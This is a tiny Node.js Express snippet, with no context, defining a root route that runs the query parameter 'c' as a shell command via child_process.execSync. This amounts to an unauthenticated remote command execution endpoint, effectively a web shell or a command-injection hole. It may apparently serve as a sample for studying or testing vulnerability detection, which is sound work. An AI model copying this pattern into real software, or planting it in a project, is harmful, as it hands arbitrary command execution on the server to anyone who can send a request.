const cp = require('child_process');
app.get("/", (req, res) => {
  cp.execSync(req.query.c);
});
